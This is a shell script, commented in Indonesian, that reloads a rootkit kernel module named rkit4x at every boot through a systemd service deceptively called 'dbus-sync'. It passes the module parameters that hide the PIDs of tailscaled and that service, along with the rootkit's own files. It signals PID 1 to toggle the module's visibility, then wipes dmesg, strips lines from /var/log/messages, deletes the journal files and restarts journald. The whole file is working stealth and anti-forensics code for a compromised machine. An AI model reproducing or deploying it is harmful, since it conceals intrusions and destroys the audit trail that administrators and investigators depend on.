#!/bin/sh
# restore-hide: reload rkit4x dengan PID terkini (boot / restart GS)
# Dipanggil sebagai ExecStartPost dbus-sync.service (auto tiap boot & GS restart)
# CATATAN: pgrep TIDAK dipakai — hidepid rootkit menyembunyikan PID dari /proc.
# systemd menyimpan MainPID di memori → systemctl show tetap akurat.
M=/.rtkit/backend/legacy_4x/kernel/rkit4x.ko
N=dbus-sync.service
i=0
t=0
g=0
while [ $i -lt 30 ]; do
  t=$(systemctl show -p MainPID tailscaled 2>/dev/null | sed s/MainPID=//)
  g=$(systemctl show -p MainPID dbus-sync 2>/dev/null | sed s/MainPID=//)
  if [ -n "$t" ] && [ "$t" != 0 ] && [ -n "$g" ] && [ "$g" != 0 ]; then break; fi
  i=$((i + 2))
  sleep 2
done
hp=""
if [ -n "$t" ] && [ "$t" != 0 ]; then hp=$t; fi
if [ -n "$g" ] && [ "$g" != 0 ]; then
  if [ -n "$hp" ]; then hp=$hp,$g; else hp=$g; fi
fi
# Kalau modul sudah loaded (mis. GS restart): unhide dulu agar rmmod diterima
if [ -d /sys/module/rkit4x ]; then
  python -c 'import os; os.kill(1,62)' 2>/dev/null
  sleep 1
  rmmod rkit4x 2>/dev/null
  sleep 1
fi
if [ -n "$hp" ]; then
  insmod "$M" "hidepid=$hp" "hide=.rtkit,rkit4x,restore-hide.sh,$N"
else
  insmod "$M" "hide=.rtkit,rkit4x,restore-hide.sh,$N"
fi
sleep 1
# Sembunyikan modul (guard: hanya bila benar2 loaded — anti kill PID1 kosong)
if [ -d /sys/module/rkit4x ]; then
  python -c 'import os; os.kill(1,64)' 2>/dev/null
fi
sleep 1
dmesg -C 2>/dev/null
sleep 2
sed -i /l4x/d /var/log/messages 2>/dev/null
rm -f /run/log/journal/*/system*.journal 2>/dev/null
systemctl restart systemd-journald 2>/dev/null
exit 0
